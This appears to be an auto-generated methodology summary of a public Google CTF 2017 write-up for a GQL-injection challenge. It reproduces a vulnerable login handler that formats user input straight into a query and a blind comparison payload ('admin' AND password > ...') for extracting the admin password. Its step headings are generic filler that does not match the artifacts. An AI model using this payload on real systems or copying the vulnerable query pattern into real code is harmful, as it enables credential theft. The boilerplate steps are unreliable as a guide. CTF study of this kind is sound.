# A7 ~ Gee cue elle (misc, 283p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B04C41500EE0871`
> Repository: p4-team/ctf
> Original path: 2017-06-17-googlectf/a7_gee_cue_elle/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-06-17-googlectf/a7_gee_cue_elle/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2017 06 17 Googlectf
**Difficulty:** 

## Description

Public 2017 06 17 googlectf write-up for A7 ~ Gee cue elle (misc, 283p).

## Concept

Public 2017 06 17 googlectf write-up for A7 ~ Gee cue elle (misc, 283p).

## Objective

Reproduce the documented solution for A7 ~ Gee cue elle (misc, 283p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

location.replace('http://'+parseInt(Math.random()*1e15)+'-abuse.web.ctfcompetition.com/login');

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** User-agent: *
Disallow: /app.yaml
Disallow: qa!

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
service: anon2-lmuwucba5we9gi5a
runtime: python27
api_version: 1
threadsafe: true

handlers:
- url: /login
  script: main.app

- url: /
  static_files: index.html
  upload: index.html

- url: /(.+)
  static_files: \1
  upload: .*[.](?!py$).*

libraries:
- name: webapp2
  version: latest
- name: jinja2
  version: latest

skip_files:
- ^(.*/)?\.bak$

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
def post(self):
    sql = "SELECT password FROM UserModel WHERE ANCESTOR IS :1 AND user = '%s'"
    query = ndb.gql(sql % self.request.get("user"), self.quota.key)
    result = query.fetch(1)
    if not result:
      self.redirect("/index.html?e=%s" % urllib.quote("Wrong username"))
    elif result[0].password != self.request.get("password"):
      raise Exception("Wrong password")
    else:
      self.response.write(self.request.get("password"))
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
admin' AND password > 'checked_password

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
SELECT password FROM UserModel WHERE ANCESTOR IS :1 AND user = 'admin' AND password > 'checked_password'

## Source

- Repository: `p4-team/ctf`
- Path: `2017-06-17-googlectf/a7_gee_cue_elle/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-06-17-googlectf/a7_gee_cue_elle/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
